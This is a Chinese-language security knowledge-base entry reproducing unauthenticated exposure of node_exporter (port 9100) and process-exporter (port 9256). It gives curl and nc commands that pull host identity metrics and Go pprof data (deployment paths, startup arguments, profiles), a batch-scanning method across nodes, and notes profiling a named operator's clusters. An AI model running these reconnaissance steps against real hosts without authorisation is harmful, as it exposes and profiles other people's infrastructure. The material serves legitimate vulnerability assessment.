# node_exporter(9100) / process-exporter(9256) 未授权暴露：/metrics 主机身份 + Go /debug/pprof/ 调试接口

## 一句话结论

node_exporter 1.8.2（9100）与 process-exporter 0.8.7（9256）默认绑 0.0.0.0 且无鉴权：
`/metrics` 泄露主机名、OS/内核、DMI 板卡序列号、MAC、磁盘、负载、socket 统计；
Go DefaultServeMux 自带的 `/debug/pprof/` 同时开放，`/debug/pprof/cmdline` 直接回二进制部署路径与启动参数。

## 前置条件

- 目标主机 9100/9256 公网可达（exporter 默认配置即如此，无需任何凭据）。
- 本机有系统级 HTTP 代理时，curl 必须加 `--noproxy '*'`，否则代理 502 会污染判定（实测踩过）。
- 本条在目标域名 A 记录解析出的 4 台主机实测：9100 命中 3/4，9256 命中 2/4，其中 1 台 ：9100 15s 超时（疑似防火墙过滤）。

## 复现（把 TARGET 换成目标 IP）

```bash
TARGET=<IP>

# 1) 指纹页
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' http://$TARGET:9100/
# 判据：200，~961B，正文 <title>Node Exporter</title>
# 9256 的 landing 更小（~168B）：<title>Named Process Exporter</title>

# 2) node_exporter 版本与主机身份指标（泄露面核心）
curl -sS --noproxy '*' http://$TARGET:9100/metrics | grep -E 'node_exporter_build_info|node_uname_info'
# 判据：node_exporter_build_info{version="1.8.2"} 1
#       node_uname_info{nodename=<主机名>,release="6.8.0-147-generic"} 1
# /metrics 全文（实测 ~190KB）还含 node_dmi_info{board_serial=…,product_name=…}、MAC、
# 磁盘、负载、node_sockstat_* socket 统计等。

# 3) Go pprof 调试接口（Go 默认注册，无需运维显式开启）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' http://$TARGET:9100/debug/pprof/
# 判据：200 ~2333B，页面标题 /debug/pprof/，列表含 allocs/goroutine/heap/profile/trace/symbol
curl -sS --noproxy '*' http://$TARGET:9100/debug/pprof/cmdline | tr '\0' ' '; echo
# 判据：回二进制部署路径，实测 /usr/local/node_exporter/node_exporter
# 9256 同样：/debug/pprof/cmdline → /usr/local/process-exporter/process-exporter

# 4) process-exporter（9256）
curl -sS --noproxy '*' http://$TARGET:9256/metrics | grep -E 'process_exporter_build_info|namedprocess'
# 判据：process_exporter_build_info{version="0.8.7"} 1
# 注意：先 grep -c namedprocess_namegroup 看进程组计数，=0 说明未配置进程模板、无进程情报（见 KB#514 负面）。

# 5) 阴性对照：证明回显是真实监听服务而非网络中间盒统一伪造
nc -v -G 4 -w 3 $TARGET 9257    # 未监听端口应 Connection refused
```

## 多节点批量

把 IP 写进文件，循环对每个节点跑 `/metrics` 指纹 grep + `/debug/pprof/cmdline`，
记录 n/n 命中率：单点 200 只算单点暴露，跨节点命中率才能证明是边缘共性配置。

## 失败时的常见原因

- 漏 `--noproxy '*'`：本机代理直接回 502，误判为服务不可用。
- 超时无回显：端口被防火墙过滤（实测一台 :9100 15s 超时），不推翻其它节点结论。
- Connection refused：服务没起或只绑 127.0.0.1。
- `/` 200 但 `/metrics` 403/401：前置了反代/白名单，此时以直连端口实测为准。

## 影响面与定级边界

- 主机侧信息泄露：主机名、OS/内核版本、DMI 板卡序列号、MAC、磁盘与负载、socket 统计。
- pprof 可直接拉 heap/goroutine/CPU profile 与 cmdline → 拿到部署路径与启动参数；
  也可做可用性消耗面验证（/debug/pprof/profile?seconds=2 → 200、耗时≈seconds）。
- 全部只读接口、无已知 RCE CVE，不构成权限获取路径 → 定级 info-leak/medium 止步。
- 直连 exporter 端口还会额外暴露 /debug/vars（expvar：cmdline+memstats），见 KB#514。

## 关联条目

- KB#502（named-process-exporter-9256-unauth-metrics-edge-caddy）：n47hg.top 集群 9256 进程画像正面案例
  （能读出 caddy/caddy_gate 进程组），是「进程画像路线」的复用模板。
- KB#514（tz-cluster-exporter-9256-namegroup-zero-vars-exposed）：同集群 9256 namegroup=0 负面情报
  （未配置进程组、画像路线证否）+ 直连端口 /debug/vars 额外开放。
- 经验：同一 operator 的不同集群 9256 配置不同，命中 9256 后必须先 `grep -c namedprocess_namegroup`
  再决定是否投入进程画像。